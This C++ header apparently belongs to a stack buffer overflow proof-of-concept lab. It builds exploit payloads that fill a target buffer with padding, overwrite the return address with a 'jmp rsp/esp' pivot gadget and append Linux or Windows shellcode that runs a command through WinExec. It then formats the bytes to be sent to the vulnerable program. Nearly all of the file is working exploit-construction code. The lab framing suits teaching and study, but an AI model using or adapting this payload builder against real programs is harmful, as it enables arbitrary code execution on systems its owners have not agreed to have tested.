#ifndef STACK_BOF_POC_LAB_PAYLOAD_HPP
#define STACK_BOF_POC_LAB_PAYLOAD_HPP

#include "binfmt.hpp"
#include "lab_config.h"
#include "shellcode.hpp"

#include <cstdint>
#include <stdexcept>
#include <string>
#include <vector>

namespace lab {

enum class Strategy { WindowsShellcode, LinuxShellcode };

struct PayloadResult {
    Bytes bytes;
    std::uint64_t offset = 0;
    unsigned pointerSize = 0;
    std::uint64_t pivot = 0;
    Strategy strategy = Strategy::LinuxShellcode;
    Shellcode shellcode;
    std::uint64_t winExecIat = 0;
    std::uint64_t exitIat = 0;
};

inline void appendAddress(Bytes &out, unsigned bits, std::uint64_t value) {
    if (bits != 32 && bits != 64) throw std::runtime_error("unsupported pointer width");
    for (unsigned i = 0; i < bits / 8; ++i)
        out.push_back(static_cast<std::uint8_t>(value >> (8 * i)));
}

inline std::uint64_t readAddress(const Bytes &d, std::size_t pos, unsigned bits) {
    const std::size_t width = bits / 8;
    if (pos + width > d.size()) throw std::runtime_error("truncated address in payload");
    std::uint64_t value = 0;
    for (std::size_t i = 0; i < width; ++i)
        value |= static_cast<std::uint64_t>(d[pos + i]) << (8 * i);
    return value;
}

inline PayloadResult buildPayload(const BinaryInfo &info, std::uint64_t requestedOffset = 0) {
    if (info.bits != 32 && info.bits != 64)
        throw std::runtime_error("unsupported word size: " + std::to_string(info.bits));

    PayloadResult out;
    out.pointerSize = info.bits / 8;
    out.offset = requestedOffset ? requestedOffset
                                 : static_cast<std::uint64_t>(LAB_BUF_SIZE) + out.pointerSize;
    if (out.offset < out.pointerSize)
        throw std::runtime_error("offset smaller than one pointer slot");

    out.pivot = info.symbol("stack_pivot");
    if (!info.bytesAt(out.pivot, {0xff, 0xe4}))
        throw std::runtime_error("stack_pivot symbol does not contain jmp rsp/esp");

    if (info.format == BinaryInfo::Format::ELF64) {
        out.strategy = Strategy::LinuxShellcode;
        out.shellcode = linuxX64();
    } else {
        out.strategy = Strategy::WindowsShellcode;
        out.winExecIat = info.imported("WinExec");
        out.exitIat = info.imported("ExitProcess");
        out.shellcode = info.bits == 32 ? windowsX86(static_cast<std::uint32_t>(out.winExecIat),
                                                     static_cast<std::uint32_t>(out.exitIat))
                                        : windowsX64(out.winExecIat, out.exitIat);
    }

    out.bytes.assign(static_cast<std::size_t>(out.offset - out.pointerSize), 'A');
    appendAddress(out.bytes, info.bits, 0);
    appendAddress(out.bytes, info.bits, out.pivot);
    out.bytes.insert(out.bytes.end(), out.shellcode.bytes.begin(), out.shellcode.bytes.end());
    return out;
}

inline std::string wireFormat(const Bytes &payload) {

    return std::to_string(payload.size()) + "\n" +
           std::string(payload.begin(), payload.end());
}

}

#endif
